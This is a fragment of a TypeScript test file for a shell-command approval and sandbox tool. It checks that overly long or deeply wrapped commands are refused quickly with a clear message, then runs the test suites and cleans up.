  for (const [argv, label] of [[['bash', '-c', `${'cd . ;'.repeat(16)}${Array.from({ length: 150_000 }, (_, i) => `w${i}`).join(' ')}`], 'names'], [[...Array<string>(8_000).fill('env'), 'x'], 'programs']] as const) {
    let message = '';
    try { recordScripts(argv, posix ? ctx : { ...ctx, env: process.env }); } catch (e) { message = (e as Error).message; }
    assert(message.includes('too many'), `a command with too many ${label} to check is refused`, message);
  }
  const refusedEarly = await outcome(rt.exec(`env ${'env '.repeat(100)}x`, 'a'));
  assert(refusedEarly.startsWith('Command refused: '), 'with a clear message', refusedEarly);
  assert(Date.now() - started < 10_000, 'long commands are read quickly');
}

async function main(): Promise<void> {
  try {
    await testApprovalRequest();
    testPreview();
    await testWhereShown();
    await testApprovedScripts();
    await testStopRunning();
    await testStopWaiting();
    await testStopSandbox();
    await testQuarantine();
  } finally {
    fs.rmSync(root, { recursive: true, force: true, maxRetries: 5 });
  }
  process.stdout.write(`\n${passed} passed, ${failed} failed\n`);
  if (failed > 0) { process.stdout.write(`${failures.join('\n')}\n`); process.exit(1); }
}

main().catch((e: unknown) => { console.error(e); process.exit(1); });
